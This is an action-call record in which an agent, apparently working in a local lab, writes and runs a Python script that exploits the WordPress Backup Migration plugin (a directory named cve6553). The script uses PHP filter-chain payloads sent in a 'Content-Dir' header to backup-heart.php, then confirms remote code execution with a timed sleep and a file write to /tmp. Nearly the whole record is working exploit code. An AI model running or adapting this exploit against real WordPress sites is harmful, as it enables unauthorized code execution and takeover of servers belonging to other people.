# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1","command":"cat \u003e /tmp/sleepcheck.py \u003c\u003c'EOF'\nimport sys, time, requests\nsys.path.insert(0,'/tmp/cve6553')\nfrom php_filter_chain import PHPFilterChainGenerator\ng=PHPFilterChainGenerator()\nep='http://127.0.0.1:32939/wp-content/plugins/backup-backup/includes/backup-heart.php'\nfor code,label in [(\"\u003c?php sleep(5);?\u003e\",'sleep5'),(\"\u003c?php fwrite(fopen('/tmp/a','w'),'A');?\u003e\",'tmpwrite')]:\n    p=g.generate_filter_chain(code)\n    t=time.time()\n    r=requests.post(ep, headers={'Content-Dir':p}, timeout=40)\n    print(label,'len',len(p),'status',r.status_code,'elapsed',round(time.time()-t,2))\nEOF\npython3 /tmp/sleepcheck.py 2\u003e\u00261 | grep -v Warning","timeout":120},"identifier":"verify_filterchain_execution_sleep"}
```

